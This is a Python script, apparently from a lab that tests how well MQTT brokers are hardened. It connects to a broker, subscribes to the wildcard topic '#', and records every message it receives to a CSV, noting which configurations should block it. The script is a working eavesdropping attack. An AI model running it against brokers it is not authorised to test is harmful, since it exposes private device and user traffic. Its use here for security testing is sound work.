#!/usr/bin/env python3
"""ATTACK 1 - Eavesdropping / sniffing.

Threat: an attacker who can connect (anonymously on C0) subscribes to the
wildcard topic '#' and reads every message in clear text.

Expected:  C0 -> captures everything.
           C1 -> connection refused (needs auth) OR ACL blocks '#'.
           C2 -> even if on-path, traffic is encrypted; this client-level
                 subscribe needs a valid cert.

Usage:  HOST=127.0.0.1 PORT=1883 python3 01_sniff.py [seconds]
"""
import sys
import time
import csv
import os
from common import make_client, target_str

DURATION = int(sys.argv[1]) if len(sys.argv) > 1 else 8
OUT = os.environ.get("OUT", "/results/sniff_capture.csv")
captured = []


def on_connect(c, u, flags, rc, props=None):
    print(f"[sniff] connect rc={rc} ({'ok' if rc == 0 else 'refused'})")
    if rc == 0:
        c.subscribe("#", qos=0)        # the whole tree


def on_message(c, u, msg):
    row = (time.time(), msg.topic, msg.payload.decode("utf-8", "replace"))
    captured.append(row)
    print(f"[sniff] {msg.topic} = {row[2]}")


def main():
    print(f"[sniff] target {target_str()} for {DURATION}s")
    user = os.environ.get("USER_", None)
    pw = os.environ.get("PASS_", None)
    c = make_client("sniffer", user, pw)
    c.on_connect = on_connect
    c.on_message = on_message
    try:
        c.connect(__import__("common").HOST, __import__("common").PORT, 60)
    except Exception as e:
        print(f"[sniff] connect FAILED: {e}")
        return
    c.loop_start()
    time.sleep(DURATION)
    c.loop_stop()
    try:
        os.makedirs(os.path.dirname(OUT), exist_ok=True)
        with open(OUT, "w", newline="") as f:
            w = csv.writer(f)
            w.writerow(["ts", "topic", "payload"])
            w.writerows(captured)
    except Exception:
        pass
    print(f"[sniff] RESULT: captured {len(captured)} messages -> {OUT}")


if __name__ == "__main__":
    main()
